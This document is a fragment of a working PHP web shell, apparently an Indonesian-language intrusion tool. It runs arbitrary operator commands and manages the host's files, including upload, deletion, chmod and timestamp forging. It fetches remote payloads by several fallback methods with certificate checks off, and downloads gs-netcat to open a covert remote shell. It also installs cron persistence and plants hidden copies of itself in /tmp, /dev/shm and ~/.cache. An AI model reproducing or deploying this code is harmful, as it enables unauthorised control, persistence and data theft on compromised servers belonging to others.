            if ($seen) return $found ? 'idup' : 'mati';
        }
    }
    list($o, $rc) = rct_run_t('pgrep -x cron; pgrep -x crond', 3);
    if ($rc !== -1 && preg_match('/^\s*\d+\s*$/m', (string)$o)) return 'idup';
    foreach (array('/run/crond.pid', '/var/run/crond.pid', '/run/cron.pid', '/var/run/cron.pid') as $pf) {
        if (@is_file($pf)) { $p = (int)trim((string)@file_get_contents($pf)); if ($p > 0 && pid_alive($p)) return 'idup (pid ' . $p . ')'; }
    }
    return $rc === -1 ? 'nggak kebaca' : 'mati';
}
function rct_cron_add($line, $marker) {
    list($cv, $crc) = rct_run_t('crontab -l', 3);
    $cvt = (string)$cv;
    $pam = (bool)preg_match('/not allowed|pam configuration|permission denied/i', $cvt);
    $cron_bin = ($crc !== -1 && $crc !== 127 && !$pam && stripos($cvt, 'not found') === false);
    $err = $pam ? 'crontab diblok pam' : '';
    if ($cron_bin) {
        $install = '( crontab -l 2>/dev/null | grep -v "' . $marker . '"; printf "%s\n" ' . escapeshellarg($line) . ' ) | crontab -';
        list($io, $irc) = rct_run_t($install, 4);
        if ($irc === 0) {
            list($chk) = rct_cron_read();
            if (strpos((string)$chk, $marker) !== false) return array(true, 'crontab', '');
            $err = 'crontab rc=0 tapi baris nggak kebaca balik.';
        } else {
            $err = 'crontab rc=' . $irc . ': ' . trim((string)$io);
        }
    }
    $cf = rct_cron_file();
    if ($cf === '') return array(false, '', $err !== '' ? $err : 'exec mati & /var/spool/cron nggak writable');
    $cur = @is_file($cf) ? (string)@file_get_contents($cf) : '';
    $keep = array();
    foreach (preg_split("/\r\n|\n|\r/", $cur) as $cl) { if (trim($cl) === '' || strpos($cl, $marker) !== false) continue; $keep[] = $cl; }
    $keep[] = $line;
    if (@file_put_contents($cf, implode("\n", $keep) . "\n", LOCK_EX) === false) return array(false, '', 'gagal nulis spool ' . $cf);
    @chmod($cf, 0600);
    if (strpos((string)@file_get_contents($cf), $marker) === false) return array(false, '', 'spool ketulis tapi marker nggak kebaca balik: ' . $cf);
    return array(true, 'spool ' . $cf, '');
}
function rct_home() {
    $home = @getenv('HOME');
    if (!$home && function_exists('posix_getpwuid') && function_exists('posix_geteuid')) {
        $pw = @posix_getpwuid(@posix_geteuid());
        if (is_array($pw) && !empty($pw['dir'])) $home = $pw['dir'];
    }
    return $home ? rtrim(str_replace('\\', '/', $home), '/') : '';
}
function rct_backup_dirs($base) {
    $home = rct_home();
    $list = array($base, @sys_get_temp_dir(), '/tmp', '/dev/shm', $home ? $home . '/.cache' : '');
    $seen = array(); $out = array();
    foreach ($list as $d) {
        $d = $d ? rtrim(str_replace('\\', '/', $d), '/') : '';
        if ($d === '' || isset($seen[$d]) || !@is_dir($d) || !@is_writable($d)) continue;
        $seen[$d] = 1; $out[] = $d;
    }
    return $out;
}
function rct_make_backups($base) {
    $made = array();
    foreach (rct_backup_dirs($base) as $d) {
        if (count($made) >= 4) break;
        $p = $d . '/.rct_' . substr(md5(__FILE__ . mt_rand()), 0, 8) . '.php';
        if (@copy(__FILE__, $p)) { @chmod($p, 0644); $made[] = $p; }
    }
    return $made;
}
function rct_tail($f, $n) {
    $fp = @fopen($f, 'r');
    if (!$fp) return 'gagal buka file';
    $size = @filesize($f);
    $chunk = 262144;
    if ($size !== false && $size > $chunk) { @fseek($fp, $size - $chunk); @fgets($fp); }
    $data = (string)@stream_get_contents($fp);
    @fclose($fp);
    $lines = preg_split("/\r\n|\n|\r/", $data);
    if (count($lines) > $n) $lines = array_slice($lines, -$n);
    return implode("\n", $lines);
}
$base = dirname(__FILE__);
$cwd  = isset($_GET['path']) ? $_GET['path'] : '';
if ($cwd === '') {
    $seed_file = '';
    if (!empty($_GET['edit']))         $seed_file = $_GET['edit'];
    elseif (!empty($_GET['view']))     $seed_file = $_GET['view'];
    elseif (!empty($_GET['target']))   $seed_file = $_GET['target'];
    elseif (!empty($_GET['img']))      $seed_file = $_GET['img'];
    elseif (!empty($_GET['download'])) $seed_file = $_GET['download'];

    if ($seed_file !== '') {
        $cwd = @is_dir($seed_file) ? $seed_file : dirname($seed_file);
    } else {
        $cwd = $base;
    }
}
$cwd = str_replace('\\', '/', $cwd);
$resolved = safe_real($cwd);
if ($resolved !== false) {
    $cwd_real = $resolved;
} else {
    $parent = dirname($cwd);
    $parent_resolved = safe_real($parent);
    if ($parent_resolved !== false) {
        $cwd_real = $parent_resolved;
    } elseif ($cwd !== '' && $cwd !== $base) {
        $cwd_real = $cwd;
    } else {
        $cwd_real = $base;
    }
}

$msg = '';
if (isset($_POST['run_cmd'])) {
    $cmd = isset($_POST['cmd']) ? (string)$_POST['cmd'] : '';
    if ($cmd !== '') {
        $via = ''; $rc = null;
        $output = rct52_exec_one(rct52_build_line($cwd_real, $cmd), $via, $rc); if ($output !== null && $cwd_real !== '' && strpos($output, '[RCT_CD_FAIL]') !== false) {
            $via2 = ''; $rc2 = null;
            $output = rct52_exec_one(rct52_build_line('', $cmd), $via2, $rc2);
            $via = $via2; $rc = $rc2;
            $retried = ' &rarr; retry tanpa cd (' . h($cwd_real) . ' nggak bisa di-cd oleh shell)';
        }

        $shell_rc = null;
        if ($output !== null && preg_match('/\[rct_rc=(-?\d+)\]/', $output, $mrc)) {
            $shell_rc = (int)$mrc[1];
            $output = preg_replace('/\s*\[rct_rc=-?\d+\]/', '', $output);
        }
        $output = trim((string)$output);
        $rc_display = ($shell_rc !== null) ? (string)$shell_rc : (($rc !== null) ? (string)$rc : 'n/a');
        if ($via === '' && $output === null) {
            $output = 'Tidak ada primitive exec yang idup (shell_exec/exec/system/passthru/popen/proc_open semua diblokir). Cek tab Info.';
            $via = 'none';
        } elseif ($output === '') {
            $output = '(no output)';
        }
        $rc_note = '';
        if ($shell_rc !== null && $shell_rc !== 0) {
            $rc_note = '<div style="color:#e3b341;font-size:11px;margin-top:6px;">Exit ' . (int)$shell_rc . ' = command-nya sendiri keluar non-zero, bukan primitive-nya gagal. '
                . '<code>id</code> keluar 1 kalau ada UID/GID yang namanya nggak ke-resolve (umum di container / LVE / jail), '
                . 'atau kalau bagian <code>cd</code> di depan gagal.</div>';
        }
        $msg = '<div style="background:#0a0e14; padding:12px; border-radius:6px; font-family:Consolas,monospace;"><b>Directory:</b> ' . h($cwd_real) . '<br><b>Command:</b> ' . h($cmd) . '<br><b>Primitive:</b> ' . h($via) . $retried . '<br><b>Exit:</b> ' . h($rc_display) . '<br><b>Output:</b><pre style="margin:8px 0 0 0; color:#7ee787; overflow-x:auto;">' . h($output) . '</pre>' . $rc_note . '</div>';
    }
}
if (isset($_GET['download']) && $_GET['download'] != '') {
    $file = $_GET['download'];
    if (@is_file($file) && @is_readable($file)) {
        header('Content-Description: File Transfer');
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="'.basename($file).'"');
        header('Content-Length: '.@filesize($file));
        header('Pragma: public');
        header('Cache-Control: must-revalidate');
        @ob_clean(); @flush(); readfile($file); exit;
    } else { $msg = 'File tidak bisa didownload'; }
}
if (isset($_GET['img']) && $_GET['img'] != '') {
    $img = $_GET['img'];
    if (@is_file($img) && @is_readable($img)) {
        $ext = strtolower(substr(strrchr($img, '.'), 1));
        if ($ext == 'jpg' || $ext == 'jpeg') header('Content-Type: image/jpeg');
        elseif ($ext == 'png') header('Content-Type: image/png');
        elseif ($ext == 'gif') header('Content-Type: image/gif');
        elseif ($ext == 'bmp') header('Content-Type: image/bmp');
        elseif ($ext == 'webp') header('Content-Type: image/webp');
        else exit;
        @readfile($img); exit;
    }
}
if (isset($_GET['delete_path']) && $_GET['delete_path'] !== '') {
        $real = safe_real($_GET['delete_path']);
        if ($real === false) {
            $msg = 'Target tidak ditemukan: ' . h($_GET['delete_path']);
        } elseif (!is_file($real) && !is_dir($real)) {
            $msg = 'Bukan file/folder valid.';
        } elseif (is_file($real)) {
            if (@unlink($real)) {
                $msg = 'File berhasil dihapus: ' . h(basename($real));
            } else {
                $e = error_get_last();
                $msg = 'Gagal hapus file: ' . h(basename($real)) . ' — ' . h(isset($e['message']) ? $e['message'] : 'unknown');
            }
        } elseif (is_dir($real)) {
            if (delete_directory($real)) {
                $msg = 'Folder berhasil dihapus: ' . h(basename($real));
            } else {
                $msg = 'Gagal hapus folder (permission/isi terkunci): ' . h(basename($real));
            }
        }
}
if (isset($_POST['action'])) {
    $action = $_POST['action'];
    $path   = isset($_POST['path']) ? $_POST['path'] : $cwd_real;
    $path_real = safe_real($path); if ($path_real === false) $path_real = $base;

    if ($action == 'save_file') {
        $file    = isset($_POST['file']) ? $_POST['file'] : '';
        $content = isset($_POST['content']) ? $_POST['content'] : '';
        if ($file != '') {
            $f = F('fpu');
            if (@$f($file, $content) !== false) { $msg = 'File berhasil disimpan'; } else { $msg = 'Gagal simpan file'; }
        }
        $cwd_real = $path_real;
    }
    
    if ($action == 'rename') {
        $old = isset($_POST['old']) ? $_POST['old'] : '';
        $new = isset($_POST['new']) ? $_POST['new'] : '';
        if ($old != '' && $new != '') {
            $dest = dirname($old) . '/' . basename($new);
            if (@rename($old, $dest)) $msg = 'Berhasil rename'; else $msg = 'Gagal rename';
        }
        $cwd_real = $path_real;
    }
    if ($action == 'chmod') {
        $target = isset($_POST['target']) ? $_POST['target'] : '';
        $mode   = isset($_POST['mode']) ? $_POST['mode'] : '';
        if ($target != '' && $mode != '') {
            $m = octdec($mode);
            if (@chmod($target, $m)) $msg = 'CHMOD berhasil'; else $msg = 'CHMOD gagal';
        }
        $cwd_real = $path_real;
    }
    if ($action == 'new_file') {
        $name = isset($_POST['name']) ? $_POST['name'] : '';
        if ($name != '') {
            $target = $path_real . '/' . basename($name);
            if (!file_exists($target)) {
                $fp = @fopen($target, 'w');
                if ($fp) { fclose($fp); $msg = 'File baru berhasil dibuat'; } else { $msg = 'Gagal buat file'; }
            } else { $msg = 'File sudah ada'; }
        }
        $cwd_real = $path_real;
    }
    if ($action == 'new_folder') {
        $name = isset($_POST['name']) ? $_POST['name'] : '';
        if ($name != '') {
            $target = $path_real . '/' . basename($name);
            if (!file_exists($target)) {
                if (@mkdir($target, 0777)) $msg = 'Folder baru berhasil dibuat'; else $msg = 'Gagal buat folder';
            } else { $msg = 'Folder sudah ada'; }
        }
        $cwd_real = $path_real;
    }
    if ($action == 'upload') {
        if (isset($_FILES['upfile']) && isset($_FILES['upfile']['tmp_name'])) {
            $name = basename($_FILES['upfile']['name']);
            $tmp  = $_FILES['upfile']['tmp_name'];
            if ($name != '' && $tmp != '') {
                if (@move_uploaded_file($tmp, $path_real . '/' . $name)) { $msg = 'Upload berhasil'; } else { $msg = 'Upload gagal'; }
            } else { $msg = 'File upload kosong'; }
        }
        $cwd_real = $path_real;
    }
    if ($action == 'touch') {
        $target = isset($_POST['target']) ? $_POST['target'] : '';
        $custom_time = isset($_POST['touch_time']) ? trim($_POST['touch_time']) : '';
        
        if ($target != '' && @file_exists($target)) {
            $time = time();
            if ($custom_time !== '') {
                $parsed = strtotime($custom_time);
                if ($parsed !== false) $time = $parsed;
            }
            
            if (@touch($target, $time)) {
                $msg = 'Timestamp berhasil diupdate ke: ' . date('Y-m-d H:i:s', $time);
            } else {
                $msg = 'Gagal update timestamp (periksa permission).';
            }
        }
        $cwd_real = $path_real;
    }
    if ($action == 'zip_folder') {
        $target = isset($_POST['target']) ? $_POST['target'] : '';
        if ($target != '' && @is_dir($target) && class_exists('ZipArchive')) {
            $zip_name = basename($target) . '_' . date('Ymd_His') . '.zip';
            $tmp = sys_get_temp_dir() . '/' . $zip_name;
            $zip = new ZipArchive();
            if ($zip->open($tmp, ZipArchive::CREATE | ZipArchive::OVERWRITE) === TRUE) {
                $zip_real = @realpath($target); if ($zip_real === false) $zip_real = $target;
                $zip_tr = false;
                $zip_files = rct52_collect_files($zip_real, false, 0, $zip_tr);
                $base_len = strlen($zip_real) + 1;
                foreach ($zip_files as $file_path) {
                    $relative_path = substr($file_path, $base_len);
                    $zip->addFile($file_path, $relative_path);
                }
                $zip->close();
                
                header('Content-Type: application/zip');
                header('Content-Disposition: attachment; filename="' . $zip_name . '"');
                header('Content-Length: ' . filesize($tmp));
                readfile($tmp);
                @unlink($tmp);
                exit;
            } else {
                $msg = 'Gagal buat file ZIP.';
            }
        } else {
            $msg = 'ZipArchive tidak tersedia atau target bukan folder.';
        }
        $cwd_real = $path_real;
    }
    if ($action == 'unzip_file') {
        $target = isset($_POST['target']) ? $_POST['target'] : '';
        $ext = strtolower(substr(strrchr($target, '.'), 1));
        if ($target == '' || !@is_file($target)) {
            $msg = 'Target bukan file valid.';
        } elseif ($ext !== 'zip') {
            $msg = 'Bukan file .zip.';
        } elseif (!class_exists('ZipArchive')) {
            $msg = 'ZipArchive tidak tersedia di PHP ini.';
        } else {
            $dirname = dirname($target);
            $folder = preg_replace('/\.zip$/i', '', basename($target));
            if ($folder === '') $folder = 'unzipped';
            $dest = $dirname . '/' . $folder;
            if (@file_exists($dest) && !@is_dir($dest)) {
                $msg = 'Gagal extract: sudah ada file bernama <code>' . h($folder) . '</code> di folder ini.';
            } else {
                $zr = wpsx_unzip_to($target, $dest);
                if ($zr[0]) {
                    $msg = 'ZIP diekstrak ke folder: <code>' . h($folder) . '</code>';
                } else {
                    $msg = 'Extract gagal: ' . h($zr[1]);
                }
            }
        }
        $cwd_real = $path_real;
    }
    if ($action == 'upload_url') {
        $url  = isset($_POST['url']) ? trim($_POST['url']) : '';
        $name = isset($_POST['urlname']) ? basename($_POST['urlname']) : '';
        if ($url === '' || $name === '') {
            $msg = 'URL atau nama file kosong';
        } else {
            $target = $path_real . '/' . $name;
            if (!preg_match('#^https?://#i', $url)) $url = 'http://' . $url;
            $blob   = false;
            $method = 'none';

            if ($blob === false && function_exists(F('cur'))) {
                $c_init = F('cur'); $c_set = F('cur_c'); $c_exec = F('cur_'); $c_close = F('cur_cl');
                $ch = @$c_init($url);
                if ($ch) {
                    @$c_set($ch, CURLOPT_RETURNTRANSFER, true);
                    @$c_set($ch, CURLOPT_FOLLOWLOCATION, true);
                    @$c_set($ch, CURLOPT_SSL_VERIFYPEER, false);
                    @$c_set($ch, CURLOPT_SSL_VERIFYHOST, 0);
                    @$c_set($ch, CURLOPT_TIMEOUT, 60);
                    @$c_set($ch, CURLOPT_USERAGENT, 'Mozilla/5.0');
                    $r = @$c_exec($ch); $code = (int)@curl_getinfo($ch, CURLINFO_HTTP_CODE);
                    @$c_close($ch);
                    if ($r !== false && $r !== '' && $code >= 200 && $code < 400) { $blob = $r; $method = 'curl_ext'; }
                }
            }
            if ($blob === false && @ini_get('allow_url_fopen')) {
                $scc = F('scc');
                $ctx = @$scc(array('http' => array('timeout' => 60, 'user_agent' => 'Mozilla/5.0', 'follow_location' => 1), 'ssl'  => array('verify_peer' => false, 'verify_peer_name' => false)));
                $f = F('fge'); $r = @$f($url, false, $ctx);
                if ($r !== false && $r !== '') { $blob = $r; $method = 'fopen'; }
            }
            if ($blob === false && function_exists(F('ex'))) {
                $e = F('ex');
                $tmp = $target . '.tmp_dl';
                @$e('curl -fsSL --max-time 60 -o ' . escapeshellarg($tmp) . ' ' . escapeshellarg($url) . ' 2>/dev/null', $o, $rc);
                if ($rc === 0 && @is_file($tmp) && @filesize($tmp) > 0) {
                    $f = F('fge'); $blob = @$f($tmp); @unlink($tmp); $method = 'curl_exec';
                }
            }
            if ($blob === false && function_exists(F('ex')) && which_bin('wget')) {
                $e = F('ex');
                $tmp = $target . '.tmp_dl';
                @$e('wget -q --timeout=60 --tries=2 --no-check-certificate -O ' . escapeshellarg($tmp) . ' ' . escapeshellarg($url) . ' 2>/dev/null', $o, $rc);
                if ($rc === 0 && @is_file($tmp) && @filesize($tmp) > 0) {
                    $f = F('fge'); $blob = @$f($tmp); @unlink($tmp); $method = 'wget_exec';
                }
            }
            if ($blob === false && function_exists(F('ex')) && which_bin('python3')) {
                $e = F('ex');
                $py = which_bin('python3');
                $tmp = $target . '.tmp_dl';
                $pyc = "import urllib.request,sys;urllib.request.urlretrieve(sys.argv[1],sys.argv[2])";
                @$e(escapeshellarg($py) . ' -c ' . escapeshellarg($pyc) . ' ' . escapeshellarg($url) . ' ' . escapeshellarg($tmp) . ' 2>/dev/null', $o, $rc);
                if ($rc === 0 && @is_file($tmp) && @filesize($tmp) > 0) {
                    $f = F('fge'); $blob = @$f($tmp); @unlink($tmp); $method = 'python_urllib';
                }
            }
            if ($blob === false && function_exists(F('ex')) && which_bin('perl')) {
                $e = F('ex');
                $tmp = $target . '.tmp_dl';
                $pc = 'use LWP::Simple; my $d = get($ARGV[0]); if ($d) { open(my $f, ">", $ARGV[1]); binmode $f; print $f $d; close $f; }';
                @$e('perl -e ' . escapeshellarg($pc) . ' ' . escapeshellarg($url) . ' ' . escapeshellarg($tmp) . ' 2>/dev/null', $o, $rc);
                if ($rc === 0 && @is_file($tmp) && @filesize($tmp) > 0) {
                    $f = F('fge'); $blob = @$f($tmp); @unlink($tmp); $method = 'perl_lwp';
                }
            }
            if ($blob === false && function_exists(F('fso'))) {
                $parts = parse_url($url);
                if ($parts && isset($parts['host'])) {
                    $host = $parts['host'];
                    $path = isset($parts['path']) ? $parts['path'] : '/';
                    if (isset($parts['query'])) $path .= '?' . $parts['query'];
                    $port = isset($parts['port']) ? (int)$parts['port'] : (($parts['scheme'] === 'https') ? 443 : 80);
                    $ssl  = ($parts['scheme'] === 'https');
                    $fso = F('fso');
                    $fp = @$fso(($ssl ? 'ssl://' : '') . $host, $port, $e, $es, 15);
                    if ($fp) {
                        $req = "GET $path HTTP/1.0\r\nHost: $host\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n";
                        @fwrite($fp, $req);
                        $raw = '';
                        while (!feof($fp)) $raw .= @fread($fp, 8192);
                        @fclose($fp);
                        $sep = strpos($raw, "\r\n\r\n");
                        if ($sep !== false) {
                            $body = substr($raw, $sep + 4);
                            if ($body !== '') { $blob = $body; $method = 'fsockopen'; }
                        }
                    }
                }
            }

            if ($blob === false) {
                $msg = 'Semua metode fetch gagal.';
            } else {
                $f = F('fpu');
                if (@$f($target, $blob) !== false) {
                    @chmod($target, 0644);
                    $msg = 'OK [' . h($method) . ']: ' . h($name) . ' (' . format_size(strlen($blob)) . ')';
                } else {
                    $msg = 'Fetch OK via [' . h($method) . '] tapi gagal tulis.';
                }
            }
        }
        $cwd_real = $path_real;
    }
}
$view = isset($_GET['view']) ? $_GET['view'] : '';
$edit = isset($_GET['edit']) ? $_GET['edit'] : '';
$server_software = isset($_SERVER['SERVER_SOFTWARE']) ? $_SERVER['SERVER_SOFTWARE'] : '-';
$server_name     = isset($_SERVER['SERVER_NAME']) ? $_SERVER['SERVER_NAME'] : '-';
$uname           = function_exists('php_uname') ? @php_uname() : '-';
$self_user       = function_exists('get_current_user') ? @get_current_user() : '-';
$server_software = isset($_SERVER['SERVER_SOFTWARE']) ? $_SERVER['SERVER_SOFTWARE'] : '-';
$server_name     = isset($_SERVER['SERVER_NAME']) ? $_SERVER['SERVER_NAME'] : '-';
$uname           = function_exists('php_uname') ? @php_uname() : '-';
$self_user       = function_exists('get_current_user') ? @get_current_user() : '-';
$open_basedir    = @ini_get('open_basedir');
$disabled_parts = array();
$df_ini_all = '';
if (function_exists('ini_get_all')) {
    $a_all = @ini_get_all(null, false);
    if (is_array($a_all) && isset($a_all['disable_functions'])) $df_ini_all = $a_all['disable_functions'];
}
$raw_sources = array(
    function_exists('ini_get') ? @ini_get('disable_functions') : '',
    function_exists('get_cfg_var') ? @get_cfg_var('disable_functions') : '',
    $df_ini_all,
);
foreach ($raw_sources as $src) {
    if (is_array($src)) $src = implode(',', $src);
    if ($src === false || $src === null) continue;
    $src = trim((string)$src);
    if ($src === '') continue;
    foreach (explode(',', $src) as $fn) {
        $fn = trim($fn);
        if ($fn === '') continue;
        $lower = strtolower($fn);
        if (in_array($lower, array('1','0','on','off','yes','no','true','false','none','null'), true)) continue;
        if (!preg_match('/^[a-zA-Z_][a-zA-Z0-9_]*$/', $fn)) continue;
        $disabled_parts[$fn] = true;
    }
}
if (function_exists('get_defined_functions')) {
    $all_fns = get_defined_functions();
    $probe_list = isset($all_fns['internal']) ? $all_fns['internal'] : array();
    foreach ($probe_list as $fn) {
        if (strpos($fn, '\\') !== false) continue;
        if (!function_exists($fn)) continue;
        if (!is_callable($fn)) {
            $disabled_parts[$fn] = true;
        }
    }
}

if (empty($disabled_parts)) {
    $disabled = 'none';
} else {
    $names = array_keys($disabled_parts);
    sort($names, SORT_NATURAL | SORT_FLAG_CASE);
    $disabled = implode(', ', $names);
}

$open_basedir = @ini_get('open_basedir');
$doc_root  = isset($_SERVER['DOCUMENT_ROOT']) ? $_SERVER['DOCUMENT_ROOT'] : '-';
$cwd_php   = @getcwd();
$ip_remote = isset($_SERVER['REMOTE_ADDR']) ? $_SERVER['REMOTE_ADDR'] : '-';
$ip_server = isset($_SERVER['SERVER_ADDR']) ? $_SERVER['SERVER_ADDR'] : '-';
$safe_mode = @ini_get('safe_mode');
$timezone  = @date_default_timezone_get();
$uptime    = @file_get_contents('/proc/uptime');
if ($uptime) { $u_arr = explode(' ', $uptime); $uptime = (int)$u_arr[0]; } else { $uptime = 0; }
$uptime_h  = $uptime ? floor($uptime/3600).'h '.floor(($uptime%3600)/60).'m' : '-';
$disk_free = function_exists('disk_free_space') ? @disk_free_space($cwd_real) : false;
$disk_total= function_exists('disk_total_space') ? @disk_total_space($cwd_real) : false;
$mem       = @file_get_contents('/proc/meminfo');
$mem_total = $mem_avail = 0;
if ($mem) {
    if (preg_match('/MemTotal:\s+(\d+)/', $mem, $m)) $mem_total = $m[1];
    if (preg_match('/MemAvailable:\s+(\d+)/', $mem, $m)) $mem_avail = $m[1];
}
$cpu = @file_get_contents('/proc/cpuinfo');
$cores = $cpu ? substr_count($cpu, 'processor') : 0;
$hostname = function_exists('gethostname') ? @gethostname() : '-';
$tab = isset($_GET['tab']) ? $_GET['tab'] : '';
if (!in_array($tab, array('shell','gs','cmd','putty','info','upurl','domain','hunt','logs','mail','inject','wpplugins','wplogin','wpud','util','cred','dbcli',''), true)) $tab = '';
$sh_dir = dirname(__FILE__) . '/.rct_shell'; $sh_pid = "$sh_dir/pid.txt"; $sh_log = "$sh_dir/out.log"; $sh_err = "$sh_dir/err.log";
$gs_dir    = dirname(__FILE__) . '/.rct_gsocket'; $gs_pid    = "$gs_dir/pid.txt"; $gs_log    = "$gs_dir/out.log"; $gs_secret = "$gs_dir/secret.txt"; $gs_bin    = "$gs_dir/gs-netcat";
function gs_bin_path() { global $gs_bin; return $gs_bin; }
function gs_present() { return @is_file(gs_bin_path()) && @is_executable(gs_bin_path()); }
function gs_arch() {
    $u = @php_uname('m');
    if (stripos($u, 'x86_64') !== false || stripos($u, 'amd64') !== false) return 'linux-x86_64';
    if (stripos($u, 'aarch64') !== false || stripos($u, 'arm64') !== false) return 'linux-aarch64';
    return null;
}
function gs_download_bin() {
    global $gs_bin; if (gs_present()) return true; $arch = gs_arch(); if (!$arch) return false;
    $urls = array("https://github.com/hackerschoice/gsocket/releases/latest/download/gs-netcat_$arch");
    $blob = null;
    foreach ($urls as $u) {
        if (function_exists(F('cur'))) {
            $c_init = F('cur'); $c_set = F('cur_c'); $c_exec = F('cur_'); $c_close = F('cur_cl');
            $ch = @$c_init($u);
            if ($ch) {
                @$c_set($ch, CURLOPT_RETURNTRANSFER, true); @$c_set($ch, CURLOPT_FOLLOWLOCATION, true);
                @$c_set($ch, CURLOPT_SSL_VERIFYPEER, false); @$c_set($ch, CURLOPT_SSL_VERIFYHOST, 0);
                @$c_set($ch, CURLOPT_TIMEOUT, 30); @$c_set($ch, CURLOPT_USERAGENT, 'curl/7.68');
                $b = @$c_exec($ch); @$c_close($ch);
                if ($b && strlen($b) > 100000) { $blob = $b; break; }
            }
        }
    }
    if (!$blob) return false;
    $f = F('fpu'); @$f($gs_bin, $blob); @chmod($gs_bin, 0755); return gs_present();
}
function gs_get_secret() {
    global $gs_secret;
    if (@is_file($gs_secret)) { $s = trim(@file_get_contents($gs_secret)); if ($s !== '') return $s; }
    if (!@is_dir(dirname($gs_secret))) return '';
    $s = bin2hex(random_bytes(32)); @file_put_contents($gs_secret, $s); @chmod($gs_secret, 0600); return $s;
}

$sh_msg = '';
$tab_ext = isset($_GET['tab']) ? $_GET['tab'] : '';
$batch_msg = '';

if (!function_exists('fn_ok')) {
    function fn_ok($f) {
        global $disabled_parts;
        if (!function_exists($f)) return false;
        if (isset($disabled_parts[$f])) return false;
        return is_callable($f);
    }
}
$crit = array(
    'exec'      => fn_ok(F('ex')),
    'shell_exec'=> fn_ok(F('she')),
    'system'    => fn_ok(F('sys')),
    'passthru'  => fn_ok(F('pas')),
    'popen'     => fn_ok(F('pop')),
    'proc_open' => fn_ok(F('pro')),
    'curl'      => function_exists(F('cur')),
    'wget'      => (bool)which_bin('wget'),
    'nc'        => (bool)which_bin('nc'),
    'python3'   => (bool)which_bin('python3'),
    'perl'      => (bool)which_bin('perl'),
    'gcc'       => (bool)which_bin('gcc'),
);
foreach (array('pcntl_exec','expect_popen','putenv','dl','mail','imap_open','mysqli_connect','fsockopen','symlink','link','chmod','copy','rename','tmpfile','glob') as $__cfn) {
    $crit[$__cfn] = fn_ok($__cfn);
}
foreach (array('bash','sh','dash','busybox','ncat','socat','python','ruby','node','php','make','nasm','git','tar','zip','unzip','openssl','base64','crontab','systemctl','docker','mysql','psql','redis-cli','nmap','tcpdump','grep','find') as $__cbin) {
    $crit[$__cbin] = (bool)which_bin($__cbin);
}

if (isset($_POST['batch_action']) && $_POST['batch_action'] !== '') {
    $ids = isset($_POST['batch_files']) ? (array)$_POST['batch_files'] : array();
    $op  = (string)$_POST['batch_action'];
    $cnt = 0;

    // Kalau ZIP, langsung proses dan exit — jangan lanjut ke delete
    if ($op === 'zip') {
        if (empty($ids)) {
            $batch_msg = 'Tidak ada file yang dipilih.';
        } else {
            $tmp = sys_get_temp_dir() . '/zip_' . bin2hex(random_bytes(6)) . '.zip';
            if (class_exists('ZipArchive')) {
                $zip = new ZipArchive();
                if ($zip->open($tmp, ZipArchive::CREATE) === TRUE) {
                    foreach ($ids as $fname) {
                        $full = $cwd_real . '/' . basename($fname);
                        if (is_file($full)) $zip->addFile($full, basename($full));
                    }
                    $zip->close();
                    header('Content-Type: application/zip');
                    header('Content-Disposition: attachment; filename="batch_' . date('Ymd_His') . '.zip"');
                    header('Content-Length: ' . filesize($tmp));
                    readfile($tmp);
                    @unlink($tmp);
                    exit;
                }
            } else {
                $batch_msg = 'ZipArchive tidak tersedia.';
            }
        }
    }
    // Kalau delete atau chmod, jalanin operasinya
    elseif ($op === 'delete' || $op === 'chmod') {
        if (empty($ids)) {
            $batch_msg = 'Tidak ada file yang dipilih.';
        } else {
            foreach ($ids as $fname) {
                $full = $cwd_real . '/' . basename($fname);
                if (!file_exists($full)) continue;
                if ($op === 'delete') {
                    if (is_dir($full)) {
                        if (delete_directory($full)) $cnt++;
                    } else {
                        if (@unlink($full)) $cnt++;
                    }
                } elseif ($op === 'chmod') {
                    $mode = isset($_POST['batch_mode']) ? octdec($_POST['batch_mode']) : 0644;
                    if (@chmod($full, $mode)) $cnt++;
                }
            }
            $batch_msg = "Batch $op: $cnt file berhasil diproses.";
        }
    } else {
        $batch_msg = 'Operasi tidak dikenali: ' . h($op);
    }
}


if (isset($_POST['kill_process'])) {
    $pid = (int)$_POST['kill_process'];
    if ($pid > 1) {
        $f = F('ex');
        $owner_out = array();
        @$f('ps -o user= -p ' . $pid . ' 2>/dev/null', $owner_out);
        $owner = trim(implode('', $owner_out));
        $current_user = function_exists('get_current_user') ? get_current_user() : 'www-data';
        @$f('kill -9 ' . $pid . ' 2>/dev/null', $o, $rc);
        if ($rc === 0) {
            $batch_msg = "PID $pid ($owner) berhasil dibunuh.";
        } else {
            $batch_msg = "Gagal kill PID $pid ($owner). Kemungkinan bukan milik $current_user.";
        }
    }
}

if (isset($_POST['persist_action'])) {
    $pa = isset($_POST['persist_action']) ? $_POST['persist_action'] : '';
    $st = rct_state_load($rct_state_file);
    if (!isset($st['backups']) || !is_array($st['backups'])) $st['backups'] = array();
    $st['backups'] = array_values(array_filter($st['backups'], 'rct52_is_file'));

    if ($pa === 'make_backups' || $pa === 'install_watchdog') {
        $target = (isset($_POST['p_target']) && trim($_POST['p_target']) !== '') ? trim($_POST['p_target']) : __FILE__;
        $when = isset($_POST['p_interval']) ? (string)$_POST['p_interval'] : '15';
        if (!in_array($when, array('1', '5', '10', '15', '30', '60', '@reboot'), true)) $when = '15';
        $mode = isset($_POST['p_mode']) ? (string)$_POST['p_mode'] : 'backup';
        $url = isset($_POST['p_url']) ? trim($_POST['p_url']) : '';

        if ($st['backups'] === array()) {
            $st['backups'] = rct_make_backups($base);
            rct_state_save($rct_state_file, $st);
        }

        if ($pa === 'make_backups') {
            // refresh: backup lama sering dari build versi sebelumnya
            $old = $st['backups'];
            $fresh = rct_make_backups($base);
            if ($fresh !== array()) {
                foreach ($old as $ob) { if (!in_array($ob, $fresh, true) && @is_file($ob)) @unlink($ob); }
                $st['backups'] = $fresh;
                rct_state_save($rct_state_file, $st);
                $msg = 'Backup baru dibuat (' . count($fresh) . ', build sekarang): <code>' . implode('</code>, <code>', array_map('h', $fresh)) . '</code>';
            } elseif ($old !== array()) {
                $msg = 'Refresh gagal — nggak ada direktori writable. Backup lama tetap dipakai: <code>' . implode('</code>, <code>', array_map('h', $old)) . '</code>';
            } else {
                $msg = 'Nggak ada direktori writable buat nyimpen backup.';
            }
        } else {
            if (!@file_exists(dirname($target))) {
                $msg = 'Target nggak valid: <code>' . h(dirname($target)) . '</code> nggak ada.';
            } elseif ($mode !== 'url' && $st['backups'] === array() && $url === '') {
